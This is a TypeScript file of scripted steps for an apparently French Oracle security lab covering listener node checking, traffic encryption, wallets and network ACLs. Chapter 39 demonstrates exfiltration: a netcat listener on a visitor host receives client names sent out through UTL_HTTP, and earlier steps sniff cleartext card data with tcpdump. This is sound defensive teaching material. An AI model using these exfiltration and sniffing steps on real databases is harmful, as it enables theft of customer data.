import type { StepExtra } from '@/labs/tutorial/oracleSteps';
import type { TutorialStep } from '@/labs/tutorial/engine';
import { oracleStepBuilders } from '@/labs/tutorial/oracleSteps';
import { APPLICATION_SCRIPT, HOSTS } from '../plan';
import { ORACLE_CONFIG } from '@/database/oracle/OracleConfig';

const ORA = HOSTS.oracle.device;
const APPLI = HOSTS.application.device;
const PC_USER = 'user';
const LISTENER_LOG = '/u01/app/oracle/diag/tnslsnr/srv-ora/listener/trace/listener.log';
const { root, oracle, sql } = oracleStepBuilders(ORA);

const personalShell = (device: string) => (id: string, input: string, expects: readonly RegExp[], extra: StepExtra = {}): TutorialStep => ({ id, device, user: PC_USER, kind: 'shell', input, expects, ...extra });
const visitor = personalShell(HOSTS.visitor.device);
const admin = personalShell(HOSTS.admin.device);
const CLIENT_SQLNET = `${ORACLE_CONFIG.HOME}/network/admin/sqlnet.ora`;
const APPLI_WALLET = '/opt/reservations/coffre';
const connectedTo = (logon: string, statements: string): string => `sqlplus -L -s '${logon}'@srv-ora/ORCL <<'FIN'\n${statements}\nFIN`;
const ODILE_READS_A_CARD = connectedTo('odile/"trois sapins dans la brume"', 'SELECT nom, carte FROM hotel.clients\nWHERE client_id = 1;');
const SERVICES_OF_MY_SESSION = connectedTo('system/Refuge-Altitude-2450', "SET PAGESIZE 0 LINESIZE 100\nSELECT network_service_banner FROM v$session_connect_info\nWHERE sid = SYS_CONTEXT('USERENV', 'SID');");
const KARIM = 'CONNECT karim/"Neige-Bleue-26"';
const HOST_ACES = 'SET LINESIZE 100\nCOLUMN host FORMAT a14\nCOLUMN privilege FORMAT a10\nCOLUMN principal FORMAT a18\nSELECT host, lower_port, privilege, principal, grant_type\nFROM dba_host_aces ORDER BY 1, 4;';
const DATABASE_LINKS = 'SET LINESIZE 100\nCOLUMN owner FORMAT a8\nCOLUMN db_link FORMAT a12\nCOLUMN username FORMAT a10\nCOLUMN host FORMAT a18\nSELECT owner, db_link, username, host FROM dba_db_links;';
const hostAce = (verb: 'APPEND' | 'REMOVE', host: string, principal: string, port?: number): string => [
  'BEGIN', `  DBMS_NETWORK_ACL_ADMIN.${verb}_HOST_ACE(`, `    host => '${host}',`,
  ...(port === undefined ? [] : [`    lower_port => ${port},`, `    upper_port => ${port},`]),
  "    ace  => xs$ace_type(privilege_list => xs$name_list('http'),", `                        principal_name => '${principal}',`,
  `                        principal_type => xs_acl.ptype_db)${verb === 'REMOVE' ? ',\n    remove_empty_acl => TRUE' : ''});`, 'END;', '/',
].join('\n');
const WEATHER_PAGE = "systemctl start nginx\necho 'Soleil, -4 degres, neige fraiche' > /var/www/html/meteo.txt\ncurl -s http://srv-appli/meteo.txt";

export const PART_SIX_STEPS: readonly TutorialStep[] = [

  visitor('ch37-visiteur', `tnsping ${HOSTS.oracle.address}/ORCL`, [/^OK \(\d+ msec\)$/m]),
  oracle('ch37-sqlnet', ORA, 'cat $ORACLE_HOME/network/admin/sqlnet.ora', [/NAMES\.DIRECTORY_PATH/], { forbids: [/VALIDNODE/] }),
  oracle('ch37-on', ORA, "cat >> $ORACLE_HOME/network/admin/sqlnet.ora <<'EOF'\nTCP.VALIDNODE_CHECKING = ON\nTCP.INVITED_NODES = (srv-appli, pc-admin)\nEOF\nlsnrctl reload", [/^The command completed successfully$/m]),
  visitor('ch37-on-visiteur', `tnsping ${HOSTS.oracle.address}/ORCL`, [/^OK \(\d+ msec\)$/m], { tail: 1 }),
  oracle('ch37-yes', ORA, "cd $ORACLE_HOME/network/admin\nsed -i 's/CHECKING = ON/CHECKING = yes/' sqlnet.ora\ngrep TCP sqlnet.ora\nlsnrctl reload | tail -n 1", [/^TCP\.VALIDNODE_CHECKING = yes$/m, /^The command completed successfully$/m]),
  visitor('ch37-yes-visiteur', `tnsping ${HOSTS.oracle.address}/ORCL`, [/^TNS-12547: TNS:lost contact$/m], { tail: 2 }),
  visitor('ch37-visiteur-sqlplus', `sqlplus -L -s karim/devine@${HOSTS.oracle.address}/ORCL`, [/^ORA-12547: TNS:lost contact$/m]),
  root('ch37-appli', APPLI, APPLICATION_SCRIPT, [/Dupin|ARRIVEE|arriv/i], { forbids: [/ORA-/] }),
  admin('ch37-admin', 'tnsping srv-ora/ORCL', [/^OK \(\d+ msec\)$/m], { tail: 1 }),
  oracle('ch37-soi-meme', ORA, `sqlplus -L -s karim/'\"Neige-Bleue-26\"'@${HOSTS.oracle.address}/ORCL`, [/^ORA-12547: TNS:lost contact$/m]),
  oracle('ch37-plus-inscrite', ORA, 'grep -i srv-ora /etc/hosts\nlsnrctl status | grep READY', [/^127\.0\.1\.1\s+/m, /status READY/]),
  oracle('ch37-liste', ORA, "cd $ORACLE_HOME/network/admin\nsed -i 's/(srv-appli, pc-admin)/(192.168.60.10, srv-appli, pc-admin)/' sqlnet.ora\ngrep INVITED sqlnet.ora\nlsnrctl reload | tail -n 1\nsqlplus -L -s karim/'\"Neige-Bleue-26\"'@192.168.60.10/ORCL <<< 'SHOW USER'", [/\(192\.168\.60\.10, srv-appli, pc-admin\)/, /^USER is "KARIM"$/m]),
  oracle('ch37-faute', ORA, "cd $ORACLE_HOME/network/admin\nsed -i 's/pc-admin)/pc-admin, srv-paye)/' sqlnet.ora\nlsnrctl reload", [/^TNS-00584: Valid node checking configuration error$/m]),
  root('ch37-faute-appli', APPLI, APPLICATION_SCRIPT, [/Dupin|ARRIVEE|arriv/i], { forbids: [/ORA-/] }),
  oracle('ch37-panne', ORA, 'lsnrctl stop | tail -n 1\nlsnrctl start | tail -n 8', [/^TNS-00584|^ TNS-00584/m, /^Listener failed to start\. See the error message\(s\) above\.\.\.$/m]),
  root('ch37-panne-appli', APPLI, APPLICATION_SCRIPT, [/ORA-12541/]),
  oracle('ch37-faute-journal', ORA, `grep resolving ${LISTENER_LOG}`, [/^Error while resolving host srv-paye$/m]),
  oracle('ch37-reparer', ORA, "cd $ORACLE_HOME/network/admin\nsed -i 's/, srv-paye//' sqlnet.ora\ngrep INVITED sqlnet.ora\nlsnrctl start | tail -n 1", [/pc-admin\)$/m, /^The command completed successfully$/m]),
  sql('ch37-register', 'ALTER SYSTEM REGISTER;', [/^System altered\.$/m]),
  root('ch37-repare-appli', APPLI, APPLICATION_SCRIPT, [/Dupin|ARRIVEE|arriv/i], { forbids: [/ORA-/] }),
  oracle('ch37-journal', ORA, `grep -A 4 'connection from ${HOSTS.visitor.address} rejected' ${LISTENER_LOG} | tail -n 5`, [/^Incoming connection from 192\.168\.60\.66 rejected/m, /\* 12546$/m]),
  oracle('ch37-compter', ORA, `grep rejected ${LISTENER_LOG} | cut -d' ' -f4 | sort | uniq -c`, [/^\s+\d+ 192\.168\.60\.10$/m, /^\s+\d+ 192\.168\.60\.66$/m]),
  root('ch37-lsnrctl-distance', APPLI, 'lsnrctl stop srv-ora', [/^TNS-01189: The listener could not authenticate the user$/m]),
  oracle('ch37-set', ORA, 'lsnrctl set log_status off', [/"log_status" set to OFF/]),
  oracle('ch37-restrictions', ORA, "echo 'ADMIN_RESTRICTIONS_LISTENER = ON' >> $ORACLE_HOME/network/admin/listener.ora\nlsnrctl reload | tail -n 1\nlsnrctl set log_status off | tail -n 1\nlsnrctl show log_status | tail -n 2", [/^TNS-12508: TNS:listener could not resolve the COMMAND given$/m, /"log_status" set to ON/]),
  oracle('ch37-vncr', ORA, 'lsnrctl show valid_node_checking_registration', [/"valid_node_checking_registration" set to $/m]),
  oracle('ch37-vncr-ecrire', ORA, "echo 'VALID_NODE_CHECKING_REGISTRATION_LISTENER = LOCAL' >> $ORACLE_HOME/network/admin/listener.ora\nlsnrctl reload | tail -n 1\nlsnrctl show valid_node_checking_registration | tail -n 2", [/"valid_node_checking_registration" set to LOCAL/]),
  visitor('ch37-nmap', `nmap -p 1521 ${HOSTS.oracle.address}`, [/^1521\/tcp\s+open\s+oracle-tns$/m]),
  oracle('ch37-exo-coffre', ORA, "cd $ORACLE_HOME/network/admin\nsed -i 's/pc-admin)/pc-admin, srv-coffre)/' sqlnet.ora\ngrep INVITED sqlnet.ora\nlsnrctl reload | tail -n 1", [/pc-admin, srv-coffre\)$/m, /^The command completed successfully$/m]),
  root('ch37-exo-coffre-test', HOSTS.vault.device, 'tnsping srv-ora/ORCL', [/^OK \(\d+ msec\)$/m], { tail: 1 }),
  visitor('ch37-exo-visiteur', `tnsping ${HOSTS.oracle.address}/ORCL`, [/^TNS-12547: TNS:lost contact$/m], { tail: 1 }),
  oracle('ch37-exo-set', ORA, 'lsnrctl set trc_level admin', [/^TNS-12508/m]),

  root('ch38-ecouter', ORA, 'tcpdump -i eth0 -w /tmp/couloir.pcap port 1521 &', [/listening on eth0/]),
  admin('ch38-odile', ODILE_READS_A_CARD, [/^Anne Dupin\s+4970-1012-3456-7890$/m]),
  root('ch38-lire', ORA, "kill %1; wait\nstrings /tmp/couloir.pcap | grep -oE 'SELECT nom.*clients|4970-[0-9-]+'", [/^SELECT nom, carte FROM hotel\.clients$/m, /^4970-1012-3456-7890$/m]),
  root('ch38-mot-de-passe', ORA, "strings /tmp/couloir.pcap | grep -io odile | sort -u\nstrings /tmp/couloir.pcap | grep -c 'trois sapins'", [/^odile$/im, /^0$/m]),
  admin('ch38-banniere', SERVICES_OF_MY_SESSION, [/^TCP\/IP NT Protocol Adapter/m, /^Encryption service for Linux/m], { forbids: [/AES256/] }),
  oracle('ch38-chiffrer', ORA, "cat >> $ORACLE_HOME/network/admin/sqlnet.ora <<'EOF'\nSQLNET.ENCRYPTION_SERVER = REQUIRED\nSQLNET.ENCRYPTION_TYPES_SERVER = (AES256)\nSQLNET.CRYPTO_CHECKSUM_SERVER = REQUIRED\nSQLNET.CRYPTO_CHECKSUM_TYPES_SERVER = (SHA256)\nEOF\ngrep CRYPT $ORACLE_HOME/network/admin/sqlnet.ora", [/^SQLNET\.ENCRYPTION_SERVER = REQUIRED$/m]),
  admin('ch38-banniere-apres', SERVICES_OF_MY_SESSION, [/^AES256 Encryption service adapter/m, /^SHA256 Crypto-checksumming service adapter/m]),
  root('ch38-reecouter', ORA, 'tcpdump -i eth0 -w /tmp/couloir2.pcap port 1521 &', [/listening on eth0/]),
  admin('ch38-odile-bis', ODILE_READS_A_CARD, [/^Anne Dupin\s+4970-1012-3456-7890$/m]),
  root('ch38-relire', ORA, "kill %1; wait\nstrings /tmp/couloir2.pcap | grep -cE 'SELECT|4970'", [/^0$/m]),
  root('ch38-reste', ORA, "strings /tmp/couloir2.pcap | grep -oE 'SERVICE_NAME=[A-Z]+|PROGRAM=[a-z]+|USER=[a-z]+'", [/^SERVICE_NAME=ORCL$/m]),
  root('ch38-panne-cause', APPLI, `echo 'SQLNET.ENCRYPTION_CLIENT = REJECTED' >> ${CLIENT_SQLNET}\ntail -n 1 ${CLIENT_SQLNET}`, [/REJECTED/]),
  root('ch38-panne', APPLI, APPLICATION_SCRIPT, [/ORA-12660: Encryption or crypto-checksumming parameters incompatible/]),
  root('ch38-reparer', APPLI, `sed -i '/ENCRYPTION_CLIENT/d' ${CLIENT_SQLNET}\n${APPLICATION_SCRIPT}`, [/^Marc Lefort\s+101/m]),
  root('ch38-script', APPLI, `grep sqlplus ${APPLICATION_SCRIPT}`, [/appli\/Traineau-Rapide-1224@srv-ora/]),
  root('ch38-portefeuille', APPLI, `mkstore -wrl ${APPLI_WALLET} -create`, [/^Oracle Secret Store Tool/m], { typed: 'Luge-En-Bois-26\nLuge-En-Bois-26' }),
  root('ch38-ranger', APPLI, `mkstore -wrl ${APPLI_WALLET} -createCredential srv-ora:1521/ORCL appli`, [/^Oracle Secret Store Tool/m], { typed: 'Traineau-Rapide-1224\nTraineau-Rapide-1224\nLuge-En-Bois-26', forbids: [/error/i] }),
  root('ch38-lister', APPLI, `mkstore -wrl ${APPLI_WALLET} -listCredential`, [/^1: srv-ora:1521\/ORCL appli$/m], { typed: 'Luge-En-Bois-26' }),
  root('ch38-client', APPLI, `cat >> ${CLIENT_SQLNET} <<'EOF'\nWALLET_LOCATION = (SOURCE = (METHOD = FILE)(METHOD_DATA = (DIRECTORY = ${APPLI_WALLET})))\nSQLNET.WALLET_OVERRIDE = TRUE\nEOF\ngrep WALLET ${CLIENT_SQLNET}`, [/^SQLNET\.WALLET_OVERRIDE = TRUE$/m]),
  root('ch38-bascule', APPLI, `sed -i 's#appli/Traineau-Rapide-1224@#/@#' ${APPLICATION_SCRIPT}\ngrep sqlplus ${APPLICATION_SCRIPT}\n${APPLICATION_SCRIPT}`, [/^sqlplus -s \/@srv-ora:1521\/ORCL/m, /^Marc Lefort\s+101/m]),
  root('ch38-etiquette', APPLI, 'sqlplus -L -s /@srv-ora/ORCL', [/^ORA-01017/m]),
  root('ch38-fichiers', APPLI, `ls -ld ${APPLI_WALLET}\nls -l ${APPLI_WALLET}\ngrep -c Traineau ${APPLI_WALLET}/*`, [/^drwx------ /m, /cwallet\.sso:0$/m, /ewallet\.p12:0$/m]),
  admin('ch38-exo-client', `sudo sh -c "echo 'SQLNET.ENCRYPTION_CLIENT = REQUIRED' >> ${CLIENT_SQLNET}"\ntail -n 1 ${CLIENT_SQLNET}`, [/^SQLNET\.ENCRYPTION_CLIENT = REQUIRED$/m]),
  admin('ch38-exo-odile', ODILE_READS_A_CARD, [/^Anne Dupin\s+4970-1012-3456-7890$/m], { tail: 3 }),
  root('ch38-exo-ecoute', ORA, 'tcpdump -i eth0 -w /tmp/ecran.pcap port 1521 &', [/listening on eth0/]),
  root('ch38-exo-ecran', APPLI, `${APPLICATION_SCRIPT} | grep Lefort`, [/^Marc Lefort\s+101/m]),
  root('ch38-exo-preuve', ORA, 'kill %1; wait\nls -l /tmp/ecran.pcap\nstrings /tmp/ecran.pcap | grep -c Lefort', [/ecran\.pcap$/m, /^0$/m]),
  root('ch38-exo-nettoyer', ORA, "shred -u /tmp/couloir.pcap\nrm /tmp/couloir2.pcap /tmp/ecran.pcap\ngrep -rl '4970-1012-3456-7890' /home /tmp /u01 2>/dev/null || echo 'Plus aucune trace'", [/^Plus aucune trace$/m]),

  sql('ch39-paquets', "COLUMN table_name FORMAT a12\nCOLUMN grantee FORMAT a10\nSELECT table_name, grantee, privilege FROM dba_tab_privs\nWHERE table_name IN ('UTL_HTTP', 'UTL_SMTP', 'UTL_TCP', 'UTL_INADDR')\nAND grantee = 'PUBLIC' ORDER BY 1;", [/^UTL_HTTP\s+PUBLIC\s+EXECUTE$/m, /^UTL_TCP\s+PUBLIC\s+EXECUTE$/m]),
  sql('ch39-karim', `${KARIM}\nSELECT utl_http.request('http://${HOSTS.visitor.address}:8080/') FROM dual;`, [/^ORA-29273: HTTP request failed$/m, /^ORA-24247: network access denied by access control list \(ACL\)$/m]),
  sql('ch39-aces', HOST_ACES, [/^\*\s+RESOLVE\s+GSMADMIN_INTERNAL/m, /^localhost\s+RESOLVE\s+ORACLE_OCM/m], { forbids: [/PUBLIC/] }),
  root('ch39-meteo', APPLI, WEATHER_PAGE, [/^Soleil, -4 degres, neige fraiche$/m]),
  sql('ch39-bruno', hostAce('APPEND', '*', 'PUBLIC'), [/^PL\/SQL procedure successfully completed\.$/m]),
  sql('ch39-meteo-lue', `${KARIM}\nSELECT utl_http.request('http://srv-appli/meteo.txt') AS meteo FROM dual;`, [/^Soleil, -4 degres, neige fraiche$/m]),
  visitor('ch39-visiteur-ecoute', 'nc -l -p 8080 > butin.txt &', [/^\[1\] \d+$/m]),
  sql('ch39-vol', `${KARIM}\nSELECT utl_http.request('http://${HOSTS.visitor.address}:8080/?' || LISTAGG(REPLACE(nom, ' ', '+'), ',')) AS r\nFROM hotel.clients_reception;`, [/ORA-29273|^R$/m], { forbids: [/ORA-24247/] }),
  visitor('ch39-butin', 'head -n 1 butin.txt', [/^GET \/\?.*Anne\+Dupin.* HTTP\/1\.1/m]),
  sql('ch39-enquete', HOST_ACES, [/^\*\s+HTTP\s+PUBLIC/m]),
  sql('ch39-fermer', hostAce('REMOVE', '*', 'PUBLIC'), [/^PL\/SQL procedure successfully completed\.$/m]),
  sql('ch39-revol', `${KARIM}\nSELECT utl_http.request('http://${HOSTS.visitor.address}:8080/') FROM dual;`, [/^ORA-24247/m]),
  sql('ch39-juste', `${hostAce('APPEND', 'srv-appli', 'HOTEL', 80)}\nCREATE FUNCTION hotel.meteo RETURN VARCHAR2 IS\nBEGIN\n  RETURN utl_http.request('http://srv-appli/meteo.txt');\nEND;\n/\nGRANT EXECUTE ON hotel.meteo TO reception;`, [/^Function created\.$/m, /^Grant succeeded\.$/m]),
  sql('ch39-juste-test', `${KARIM}\nSELECT hotel.meteo FROM dual;\nSELECT utl_http.request('http://srv-appli/meteo.txt') FROM dual;`, [/^Soleil, -4 degres, neige fraiche$/m, /^ORA-24247/m]),
  sql('ch39-lien', "CREATE PUBLIC DATABASE LINK direction\n  CONNECT TO odile IDENTIFIED BY \"trois sapins dans la brume\"\n  USING 'srv-ora:1521/ORCL';", [/^Database link created\.$/m]),
  sql('ch39-lien-karim', `${KARIM}\nSELECT nom, carte FROM hotel.clients_reception WHERE client_id = 1;\nSELECT nom, carte FROM hotel.clients@direction WHERE client_id = 1;`, [/^Anne Dupin\s+4970-1012-3456-7890$/m]),
  sql('ch39-liens', DATABASE_LINKS, [/^PUBLIC\s+DIRECTION\s+ODILE/m]),
  sql('ch39-lien-supprimer', 'DROP PUBLIC DATABASE LINK direction;', [/^Database link dropped\.$/m]),
  sql('ch39-lien-droits', "COLUMN grantee FORMAT a24\nCOLUMN privilege FORMAT a30\nSELECT grantee, privilege FROM dba_sys_privs\nWHERE privilege LIKE 'CREATE%DATABASE LINK' ORDER BY 2, 1;", [/^DBA\s+CREATE PUBLIC DATABASE LINK$/m], { forbids: [/^(KARIM|LUCIE|HOTEL|APPLI)\s/m] }),
  sql('ch39-exo-lucie', `GRANT EXECUTE ON hotel.meteo TO comptabilite;\nCONNECT lucie/"Renne-Rouge-26"\nSELECT hotel.meteo FROM dual;\nSELECT COUNT(*) FROM user_host_aces;`, [/^Soleil, -4 degres, neige fraiche$/m, /^\s+0$/m]),
  sql('ch39-exo-surveillance', `CONNECT / as sysdba\nCOLUMN qui FORMAT a14\nCOLUMN ou FORMAT a24\nCOLUMN quoi FORMAT a10\nSELECT principal AS qui, host || ':' || lower_port AS ou, privilege AS quoi\nFROM dba_host_aces\nWHERE principal NOT IN (SELECT username FROM dba_users WHERE oracle_maintained = 'Y')\nUNION ALL\nSELECT owner, db_link, 'LIEN' FROM dba_db_links WHERE username IS NOT NULL;`, [/^HOTEL\s+srv-appli:80\s+HTTP$/m], { forbids: [/PUBLIC|LIEN/] }),
];
